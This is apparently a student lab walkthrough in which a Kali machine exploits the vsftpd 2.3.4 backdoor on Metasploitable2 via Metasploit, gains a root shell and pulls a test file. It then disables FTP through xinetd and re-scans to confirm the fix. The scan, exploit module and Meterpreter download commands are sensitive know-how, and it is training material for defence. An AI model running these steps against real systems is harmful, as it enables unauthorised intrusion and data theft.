# Attack and Remediation Walkthrough

### Lab details

- **Attacker:** Kali Linux; the recorded listener address was `10.0.2.6`.
- **Victim:** Metasploitable2; the captured target address was `10.0.2.9`.
- **Platform:** VirtualBox.
- **Tools observed:** Nmap, Metasploit Framework/Meterpreter, Linux shell tools, `netstat`, nano, and xinetd.
- **Test data:** `/tmp/exfil_test.txt`, containing a harmless line of simulated lab data.

Note: These IPs are examples from the captured run, not addresses to scan outside the authorized lab.

## 1. Identify the victim and enumerate services

The victim's `ifconfig` output identified its lab interface and address. From Kali, the following scan used default Nmap scripts and service/version detection:

```bash
nmap -sVC -T4 10.0.2.9
```

The visible results included **21/tcp open, FTP, vsftpd 2.3.4**. Nmap also reported anonymous FTP login and unencrypted FTP control/data connections. Other services were exposed, including SSH and Telnet; In this exercise, we only focused on the FTP path rather than attempting to remediate the whole host. The screenshots show only portions of the complete scan output.

![Victim interface showing 10.0.2.9](../screenshots/02-img.png)
![Continuation of the initial Nmap scan showing further service and host information](../screenshots/03-img.png)

*Evidence 01 — Metasploitable2 interface and target address.*

![Initial Nmap scan showing FTP, SSH, Telnet and other services](../screenshots/01-img.png)

*Evidence 02 — Additional visible scan output and host information.*

![Close-up of FTP service and anonymous login findings](../screenshots/04-img.png)

## 2. Select the backdoor module and obtain access

I launched the Metasploit Framework by running `msfconsole` on Kali Linux machine. Since the Nmap scan had identified **vsftpd 2.3.4** running on the target's port 21. 
![Starting Metasploit Framework](../screenshots/05-img.png)

So, I searched Metasploit for modules associated with vsftpd and the search returned two relevant modules: one for denial-of-service vulnerability in vsftpd 2.3.2 and earlier, and another for the **vsftpd 2.3.4 backdoor**. Because the target was running version 2.3.4, I selected the backdoor module with `use`:
```text
search vsftpd
use exploit/unix/ftp/vsftpd_234_backdoor
```
![Metasploit search results for vsftpd modules](../screenshots/06-img.png)
![Selecting the vsftpd backdoor module](../screenshots/07-img.png)

I configured the target address (RHOSTS) as the Metasploitable2 IP and the local host address (LHOST) as the Kali IP. I then ran the exploit. Metasploit’s automatic check reported that the target appeared vulnerable, and the subsequent output reported that the backdoor had spawned and a Meterpreter session had opened.

![Exploit output reporting a spawned backdoor and an opened Meterpreter session](../screenshots/08-img.png)

## 3. Inspect privileges

I used the `shell` command in Meterpreter to open a command shell on the Metasploitable2 target. To check my current environment and privileges, I ran `pwd` and `sudo -l`. 
The `pwd` command returned `/root`, and `sudo -l` reported that the **root user** could run commands as any user. This indicated that the shell was already operating in a root-identified context, so I did not perform a separate privilege-escalation step. 

![Shell output showing /root and sudo privileges for root](../screenshots/09-img.png)

## 4. Simulate data exfiltration

To simulate data exfiltration safely, I created a harmless test file name `exfil_test.txt` in the target's `/tmp/` directory. I then used the `cat` command to verify its contents before transferring it to kali. 
```bash
echo "simulated lab data for exfiltration test" > /tmp/exfil_test.txt
cat /tmp/exfil_test.txt
```
![Creating and displaying the harmless test file](../screenshots/10-img.png)

In Meterpreter, the victim's `/tmp` listing showed a 41-byte `exfil_test.txt` and also downloaded the test file into the local home kali directory:

```text
download /tmp/exfil_test.txt /home/kali/exfil_test.txt
```
![Meterpreter listing of the victim file and completed download](../screenshots/11-img.png)

Meterpreter reported that the download had completed. Then checked the destination directory on Kali and confirmed that exfil_test.txt was present with a size of 41 bytes.

![Kali home directory listing showing the downloaded file](../screenshots/12-img.png)

## 5. Switch to the defender: remove the victim copy

I switched to the Metasploitable2 console to begin the defensive phase. First, I listed the contents of the /tmp directory and confirmed that exfil_test.txt was present. 

![Victim /tmp directory listing with the dummy file](../screenshots/13-img.png)

I then removed the test file and listed the directory again to verify that the victim-side copy was no longer there.:

```bash
sudo rm -f /tmp/exfil_test.txt
ls -la /tmp/
```
![Removal of the dummy file and victim directory listing afterward](../screenshots/14-img.png)

## 6. Investigate the FTP listener
I checked which processes were listening on ports 21 and 6200 on the Metasploitable2 machine. The output showed that xinetd was listening on port 21:
```bash
sudo netstat -tulnp | grep -E ':(21|6200)([[:space:]]|$)'
```
![Filtered listener output showing xinetd on port 21](../screenshots/15-img.png)

A search of the xinetd configuration found `/etc/xinetd.d/vsftpd`, including `server = /usr/sbin/vsftpd`:

```bash
grep -Rin vsftpd /etc/xinetd.conf /etc/xinetd.d 2>/dev/null
```
![Search results locating the xinetd vsftpd configuration](../screenshots/16-img.png)

## 7. Disable the vulnerable FTP entry

I opened the vsftpd service configuration file at `/etc/xinetd.d/vsftpd` in nano and set the following option to disable the FTP service:
```text
disable = yes
```
![Nano showing disable equals yes in the xinetd FTP service definition](../screenshots/17-img.png)

After saving the file, I reloaded xinetd to apply the change:
```bash
sudo /etc/init.d/xinetd reload
```
I then ran another local netstat check for ports 21 and 6200. The command returned no matching output, indicating that neither port had a listener at the time of the check.

Note: Disabling the FTP service does not by itself confirm that all attacker sessions have ended or that the machine is fully secure.

![Saved configuration, successful xinetd reload and no matching listener output](../screenshots/18-img.png)

## 8. Re-test from Kali

To verify the change from the attacker’s perspective, I returned to Kali Linux and repeated the Nmap scan against the Metasploitable2 target:
```bash
nmap -sVC -T4 10.0.2.9
```
In the post-change results, FTP on port 21 was no longer listed as open, indicating that disabling its xinetd entry had closed the exposed FTP path.
![Post-change scan showing SSH open on 22 and no FTP on 21 in the visible results](../screenshots/19-img.png)

## Further validation and lessons learned
This project helped me understand that a security exercise doesn’t end after gaining access or disabling a vulnerable service. Validation, evidence collection, and containment are also important.

For future exercises, I would:
- **Isolate the lab:** Place both VMs on a VirtualBox Internal Network, disable other adapters, and confirm connectivity before scanning.
- **Run a targeted re-test:** Scan ports 21 and 6200 from Kali to explicitly check their external state after remediation.
- **Investigate the compromise:** Review logs and check for existing attacker sessions. Removing a test file or disabling a listener alone does not prove that a compromised machine is clean.
- **Strengthen the evidence trail:** Record commands such as id, file hashes, complete scan output, and timestamps to make the results easier to verify.
- **Apply appropriate incident response:** On a real system, follow incident-response procedures and consider a trusted rebuild or properly patched deployment. Metasploitable2 is intentionally vulnerable and is not a production-hardening guide.

